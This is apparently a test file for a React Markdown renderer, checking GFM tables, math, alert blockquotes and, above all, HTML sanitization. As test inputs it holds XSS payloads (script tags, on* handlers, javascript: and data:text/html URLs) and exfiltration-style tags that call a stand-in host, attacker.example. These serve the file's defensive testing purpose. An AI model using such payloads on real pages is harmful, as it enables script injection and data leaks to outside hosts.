import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, it, expect, vi } from "vitest";
import { sanitize } from "hast-util-sanitize";
import type { Element, Root } from "hast";

import {
  MarkdownRenderer,
  MARKDOWN_SANITIZE_SCHEMA,
} from "#/components/features/markdown/markdown-renderer";

describe("MarkdownRenderer", () => {
  it("renders GFM tables (a GFM-only feature)", () => {
    const md = [
      "| Col A | Col B |",
      "| ----- | ----- |",
      "| 1     | 2     |",
    ].join("\n");

    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);

    const table = container.querySelector("table");
    expect(table).not.toBeNull();
    expect(container.querySelectorAll("th")).toHaveLength(2);
    expect(container.querySelectorAll("td")).toHaveLength(2);
  });

  it("renders GFM strikethrough", () => {
    const { container } = render(
      <MarkdownRenderer>{"~~struck~~ word"}</MarkdownRenderer>,
    );
    expect(container.querySelector("del")).not.toBeNull();
    expect(screen.getByText("struck").tagName.toLowerCase()).toBe("del");
  });

  it("renders GFM task list checkboxes", () => {
    const md = ["- [x] done", "- [ ] todo"].join("\n");
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const checkboxes = container.querySelectorAll('input[type="checkbox"]');
    expect(checkboxes).toHaveLength(2);
    expect((checkboxes[0] as HTMLInputElement).checked).toBe(true);
    expect((checkboxes[1] as HTMLInputElement).checked).toBe(false);
  });

  it("renders inline HTML embedded in markdown", () => {
    const md = "Hello <mark>world</mark> and <kbd>Ctrl+C</kbd>";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("mark")?.textContent).toBe("world");
    expect(container.querySelector("kbd")?.textContent).toBe("Ctrl+C");
  });

  it("renders <details>/<summary> for collapsible sections", () => {
    const md = [
      "<details>",
      "<summary>Show more</summary>",
      "",
      "Hidden content",
      "</details>",
    ].join("\n");
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("details")).not.toBeNull();
    expect(container.querySelector("summary")?.textContent).toBe("Show more");
  });

  it("strips <script> tags via rehype-sanitize", () => {
    const md = "Hello<script>window.__pwn = true;</script> world";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("script")).toBeNull();
    // The text content surrounding the script must still be there.
    expect(container.textContent).toContain("Hello");
    expect(container.textContent).toContain("world");
  });

  it("strips inline event handlers (onclick, etc.) via rehype-sanitize", () => {
    const md = '<button onclick="window.__pwn=true">Click me</button>';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const button = container.querySelector("button");
    // The element itself may pass through (it's a normal HTML button) but
    // the onclick attribute must be gone.
    if (button) {
      expect(button.getAttribute("onclick")).toBeNull();
    }
  });

  it("strips javascript: URLs in anchor hrefs", () => {
    // Use raw HTML so we test the sanitizer end-to-end (markdown's own
    // link syntax escapes this differently).
    const md = '<a href="javascript:alert(1)">click</a>';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const anchor = container.querySelector("a");
    // Two acceptable sanitize outcomes:
    //   (1) the anchor is stripped entirely → `anchor === null`,
    //   (2) the anchor survives but its dangerous href was dropped.
    // What's NOT acceptable is keeping the javascript: URL. Assert
    // explicitly in both branches so we never accidentally pass on a
    // sanitizer that smuggles the link through unmodified by removing
    // the surrounding wrapper (in which case the `if (anchor)` check
    // would short-circuit silently).
    if (anchor === null) {
      // Sanitizer dropped the anchor entirely — verifiably safe.
      expect(anchor).toBeNull();
    } else {
      expect(anchor.getAttribute("href") ?? "").not.toMatch(/^javascript:/i);
    }
  });

  it("does not honor `style` attributes (CSS-injection class of attacks)", () => {
    // CSS can be a side channel for data exfiltration
    // (`background-image: url("https://attacker.example/?cookie=…")`) or
    // for clickjacking/UI redress (`position: fixed; top: 0; …`). Our
    // schema deliberately omits `style` from the allowed attribute list
    // so the sanitizer drops it.
    const md =
      "<div style=\"background:url('https://attacker.example/exfil')\">x</div>";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const div = container.querySelector("div");
    expect(div).not.toBeNull();
    // The style attribute must be gone (or at minimum not contain the
    // attacker URL).
    expect(div?.getAttribute("style") ?? "").not.toMatch(/attacker\.example/i);
    expect(div?.getAttribute("style")).toBeNull();
  });

  it("blocks data:text/html URLs in img src", () => {
    // `data:` covers arbitrary mime types, not just images — allowing
    // it on `<img src>` would let an authored doc round-trip an HTML
    // document with no schema validation. Our protocol allow-list for
    // src is restricted to http(s).
    const md = '<img src="data:text/html,<script>alert(1)</script>" alt="x">';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const img = container.querySelector("img");
    // The sanitizer may either drop src entirely or drop the whole tag —
    // either way the data:text/html URL must not survive.
    expect(img?.getAttribute("src") ?? "").not.toMatch(/^data:/i);
  });

  it("strips other inline event handlers (onerror, onload, onmouseover)", () => {
    const cases = [
      '<img src="https://example.com/x.png" onerror="window.__pwn=1">',
      '<div onmouseover="window.__pwn=1">hover</div>',
      '<a href="https://example.com" onfocus="window.__pwn=1">link</a>',
    ];
    for (const md of cases) {
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      // Whichever tag survived must not carry an on* handler attribute.
      const element = container.querySelector("img, div, a");
      if (element) {
        for (const attr of element.getAttributeNames()) {
          expect(attr.toLowerCase()).not.toMatch(/^on/);
        }
      }
    }
  });

  it("keeps http(s) and mailto: URLs intact", () => {
    const md =
      "[external](https://example.com) and [mail](mailto:a@example.com)";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const anchors = container.querySelectorAll("a");
    const hrefs = Array.from(anchors).map((a) => a.getAttribute("href"));
    expect(hrefs).toContain("https://example.com");
    expect(hrefs).toContain("mailto:a@example.com");
  });

  it("drops <iframe> tags (not in the allow-list)", () => {
    const md = '<iframe src="https://evil.example.com"></iframe>';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("iframe")).toBeNull();
  });

  it("strips raw HTML when allowHtml=false", () => {
    const md = "Hello <mark>world</mark>";
    const { container } = render(
      <MarkdownRenderer allowHtml={false}>{md}</MarkdownRenderer>,
    );
    // <mark> should not be parsed; the text should still appear.
    expect(container.querySelector("mark")).toBeNull();
    expect(container.textContent).toContain("world");
  });

  describe("math rendering (KaTeX)", () => {
    it("renders inline math ($...$) as MathML instead of raw source", () => {
      const md = "The area is $ax^2+bx+c=0$ for real numbers.";
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      const math = container.querySelector("math");
      expect(math).not.toBeNull();
      expect(container.textContent).not.toContain("$ax^2+bx+c=0$");
      expect(container.textContent).toContain("ax^2+bx+c=0");
    });

    it("renders block math ($$...$$) as MathML instead of raw source", () => {
      const md = "$$x = \\frac{-b \\pm \\sqrt{b^2-4ac}}{2a}$$";
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      const math = container.querySelector("math");
      expect(math).not.toBeNull();
      expect(math?.querySelector("mfrac")).not.toBeNull();
      expect(container.textContent).not.toContain("$$x =");
    });

    it("still renders math when allowHtml=false (user messages)", () => {
      const md = "What is $1+1$?";
      const { container } = render(
        <MarkdownRenderer allowHtml={false}>{md}</MarkdownRenderer>,
      );
      expect(container.querySelector("math")).not.toBeNull();
      expect(container.textContent).not.toContain("$1+1$");
    });

    it("degrades gracefully (no crash, source text preserved) for unparsable math", () => {
      const md = "Broken: $\\frac{1}{$ end.";
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      // KaTeX must not throw and take down the whole render; some
      // representation of the content should still be present.
      expect(container.textContent).toContain("Broken:");
      expect(container.textContent).toContain("end.");
    });

    it("with enableMath=false, leaves dollar signs as literal text instead of parsing math", () => {
      // Regression: a shell command like `for i in $(seq -w 1 2100); do ...`
      // or a price list like `$5 and $10` has two dollar signs and used to
      // be swallowed by remark-math's single-`$` heuristic and rendered as
      // garbled KaTeX glyphs. `enableMath={false}` is what user-authored
      // chat text now passes to opt out of that entirely.
      const md = "for i in $(seq -w 1 2100); do : > many/f$i.txt; done";
      const { container } = render(
        <MarkdownRenderer enableMath={false}>{md}</MarkdownRenderer>,
      );
      expect(container.querySelector("math")).toBeNull();
      expect(container.textContent).toBe(md);
    });

    it("with enableMath=false, does not parse $$...$$ as display math either", () => {
      const md = "$$x = 1$$";
      const { container } = render(
        <MarkdownRenderer enableMath={false}>{md}</MarkdownRenderer>,
      );
      expect(container.querySelector("math")).toBeNull();
      expect(container.textContent).toContain("$$x = 1$$");
    });
  });

  // @spec BF-518 — a pasted command lost its backslashes on screen
  describe("keepBackslashes", () => {
    it.each([
      String.raw`echo x \| y`,
      String.raw`find . -name '*.html' -exec wc -c {} \; | sort`,
      String.raw`cd C:\_build\#1 && grep "a\.b\*" log.txt`,
    ])("shows %s as it was typed", (typed) => {
      const { container } = render(
        <MarkdownRenderer keepBackslashes enableMath={false}>
          {typed}
        </MarkdownRenderer>,
      );
      expect(container.textContent).toBe(typed);
    });

    it("still draws Markdown, and authored text keeps its escapes", () => {
      const typed = render(
        <MarkdownRenderer keepBackslashes>
          {"**bold** and `co\\|de`"}
        </MarkdownRenderer>,
      ).container;
      expect(typed.querySelector("strong")?.textContent).toBe("bold");
      expect(typed.querySelector("code")?.textContent).toBe("co\\|de");
      const authored = render(
        <MarkdownRenderer>{"not \\*emphasis\\*"}</MarkdownRenderer>,
      ).container;
      expect(authored.textContent).toBe("not *emphasis*");
    });
  });

  describe("GitHub-style alert blockquotes", () => {
    const ALERT_CASES: Array<{ marker: string; label: string }> = [
      { marker: "NOTE", label: "Note" },
      { marker: "TIP", label: "Tip" },
      { marker: "IMPORTANT", label: "Important" },
      { marker: "WARNING", label: "Warning" },
      { marker: "CAUTION", label: "Caution" },
    ];

    it.each(ALERT_CASES)(
      "renders the $marker alert with title and body",
      ({ marker, label }) => {
        const md = [`> [!${marker}]`, "> Body content for the alert."].join(
          "\n",
        );
        const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);

        const alert = screen.getByTestId(
          `markdown-alert-${marker.toLowerCase()}`,
        );
        expect(alert).not.toBeNull();
        // Title label must appear and the original `[!TYPE]` marker must not.
        expect(alert.textContent).toContain(label);
        expect(alert.textContent).toContain("Body content for the alert.");
        expect(alert.textContent).not.toContain(`[!${marker}]`);
        // The styled alert is rendered as a <div>, not a <blockquote>.
        expect(container.querySelector("blockquote")).toBeNull();
      },
    );

    it("accepts the marker with lowercase casing", () => {
      const md = ["> [!warning]", "> mixed-case body"].join("\n");
      render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      const alert = screen.getByTestId("markdown-alert-warning");
      expect(alert.textContent).toContain("Warning");
      expect(alert.textContent).toContain("mixed-case body");
    });

    it("renders the linked-issue example end-to-end", () => {
      // The exact snippet from the bug report.
      const md = [
        "> [!WARNING]",
        "> This project is in sandbox phase. It may be vibecoded, untested, or out of date. OpenHands takes no responsibility for the code or its support. [Learn more](https://github.com/OpenHands/incubator-program).",
      ].join("\n");

      render(<MarkdownRenderer includeStandard>{md}</MarkdownRenderer>);

      const alert = screen.getByTestId("markdown-alert-warning");
      expect(alert.textContent).toContain("Warning");
      expect(alert.textContent).toContain("This project is in sandbox phase.");
      expect(alert.textContent).not.toContain("[!WARNING]");
      // The inline link inside the alert body still renders as an anchor.
      const link = alert.querySelector("a");
      expect(link?.getAttribute("href")).toBe(
        "https://github.com/OpenHands/incubator-program",
      );
    });

    it("leaves regular blockquotes (no [!TYPE] marker) as <blockquote>", () => {
      const md = ["> Just a normal quote.", "> Second line."].join("\n");
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      expect(container.querySelector("blockquote")).not.toBeNull();
      expect(screen.queryByTestId(/^markdown-alert-/)).toBeNull();
    });

    it("does not treat unknown alert types as alerts", () => {
      const md = ["> [!UNKNOWN]", "> body"].join("\n");
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      expect(screen.queryByTestId(/^markdown-alert-/)).toBeNull();
      // Falls back to a regular blockquote that still contains the literal
      // marker text so the user can see what they wrote.
      const bq = container.querySelector("blockquote");
      expect(bq).not.toBeNull();
      expect(bq?.textContent).toContain("[!UNKNOWN]");
    });

    it("survives rehype-sanitize (className passes through unchanged)", () => {
      // Regression guard: if a future schema change strips className from
      // the blockquote, the renderer would fall back to a plain blockquote
      // and the test-id would disappear.
      const md = ["> [!WARNING]", "> sanitized body"].join("\n");
      render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      expect(screen.getByTestId("markdown-alert-warning")).not.toBeNull();
    });
  });
});

// Direct tests against MARKDOWN_SANITIZE_SCHEMA. End-to-end
// MarkdownRenderer tests can't reach these because our custom `anchor`
// component always hard-codes target/rel — so even a buggy schema (one
// that strips `rel` from HAST) would still produce a safe-looking final
// `<a>`. We run `hast-util-sanitize` directly on hand-built HAST trees
// to assert what the schema does and doesn't pass through.
describe("MARKDOWN_SANITIZE_SCHEMA", () => {
  function makeAnchor(properties: Record<string, unknown>): Root {
    return {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties,
          children: [{ type: "text", value: "link" }],
        } as Element,
      ],
    };
  }

  function firstAnchor(tree: Root): Element | null {
    const node = tree.children[0];
    return node && node.type === "element" ? (node as Element) : null;
  }

  it("preserves space-separated rel values on raw HTML anchors (regression for fc208bc)", () => {
    // The old schema used `["rel", "noopener", "noreferrer", "nofollow"]`,
    // which is rehype-sanitize's "exact match against allowed values"
    // form — it would reject `rel="noopener noreferrer"` (the canonical
    // safe-link incantation) because the *combined* string isn't in the
    // allowed-values list. With the fix this test must pass: rel is
    // preserved verbatim.
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        target: "_blank",
        rel: "noopener noreferrer",
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const a = firstAnchor(tree);
    expect(a).not.toBeNull();
    // hast-util-sanitize stores `rel` as an array of tokens; reassemble.
    const relProp = a?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel).toBe("noopener noreferrer");
    expect(a?.properties?.target).toBe("_blank");
    expect(a?.properties?.href).toBe("https://example.com");
  });

  it("preserves rel even when it carries unusual but-safe tokens like `nofollow ugc`", () => {
    // `rel` keywords never execute code or navigate, so allowing any
    // value is safe. This locks that property in.
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        rel: "nofollow ugc",
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const a = firstAnchor(tree);
    const relProp = a?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel).toBe("nofollow ugc");
  });
});

describe("MarkdownRenderer images", () => {
  // Every attribute and element that makes a browser fetch something by itself.
  const loadingUrls = (container: HTMLElement) =>
    Array.from(
      container.querySelectorAll(
        "[src], [srcset], [poster], [background], [data], link, image, use, object, embed",
      ),
    ).map((element) => element.outerHTML);

  it.each([
    ["markdown", "![secret](https://attacker.example/?d=1)"],
    ["an <img> tag", '<img src="https://attacker.example/?d=1" alt="secret">'],
    ["a protocol-relative URL", "![secret](//attacker.example/?d=1)"],
    ["a backslash URL", '<img src="/\\attacker.example/?d=1" alt="secret">'],
    [
      "srcset",
      '<img src="https://attacker.example/a" srcset="https://attacker.example/b 2x" alt="secret">',
    ],
  ])(
    "asks before loading another site's image from %s",
    async (_name, markdown) => {
      // Arrange
      const user = userEvent.setup();
      const { container } = render(
        <MarkdownRenderer>{markdown}</MarkdownRenderer>,
      );
      expect(loadingUrls(container)).toEqual([]);
      const show = screen.getByRole("button", { name: /secret/ });

      // Act
      await user.click(show);

      // Assert
      const img = container.querySelector("img")!;
      expect(new URL(img.src).host).toBe("attacker.example");
      expect(img).toHaveAttribute("referrerpolicy", "no-referrer");
      expect(img).toHaveAttribute("loading", "lazy");
      expect(img).not.toHaveAttribute("srcset");
    },
  );

  it.each([
    '<picture><source srcset="https://attacker.example/?d=1"><img src="/logo.png"></picture>',
    '<video src="https://attacker.example/?d=1" poster="https://attacker.example/p" autoplay></video>',
    '<audio src="https://attacker.example/?d=1" autoplay></audio>',
    '<svg><image href="https://attacker.example/?d=1"/></svg>',
    '<object data="https://attacker.example/?d=1"></object><embed src="https://attacker.example/?d=1">',
    '<table background="https://attacker.example/?d=1"><tr><td background="https://attacker.example/?d=1">x</td></tr></table>',
    '<input type="image" src="https://attacker.example/?d=1">',
    '<link rel="stylesheet" href="https://attacker.example/?d=1">',
    '<style>@import "https://attacker.example/?d=1";</style>',
  ])("lets no other tag load from another site: %s", (markdown) => {
    const { container } = render(
      <MarkdownRenderer>{markdown}</MarkdownRenderer>,
    );

    expect(loadingUrls(container).join("")).not.toContain("attacker.example");
  });

  it.each(["/logo.png", `${window.location.origin}/api/file.png`])(
    "loads the app's own image %s at once",
    (src) => {
      render(<MarkdownRenderer>{`![Logo](${src})`}</MarkdownRenderer>);

      expect(screen.getByRole("img", { name: "Logo" })).toHaveAttribute(
        "src",
        src,
      );
    },
  );

  it("asks again when the address changes after the click", async () => {
    const user = userEvent.setup();
    const { container, rerender } = render(
      <MarkdownRenderer content="![a](https://one.example/a)" />,
    );
    await user.click(screen.getByRole("button"));

    rerender(<MarkdownRenderer content="![a](https://two.example/?d=1)" />);

    expect(loadingUrls(container)).toEqual([]);
  });

  it("does not follow the link around a blocked image", async () => {
    const user = userEvent.setup();
    const onClick = vi.fn((event: React.MouseEvent) => event.defaultPrevented);
    render(
      <div onClick={onClick}>
        <MarkdownRenderer
          includeStandard
          content="[![badge](https://img.example/b.svg)](https://ci.example)"
        />
      </div>,
    );

    await user.click(screen.getByRole("button", { name: /badge/ }));

    expect(screen.getByRole("img", { name: "badge" })).toBeInTheDocument();
    expect(onClick).not.toHaveBeenCalled();
  });
});
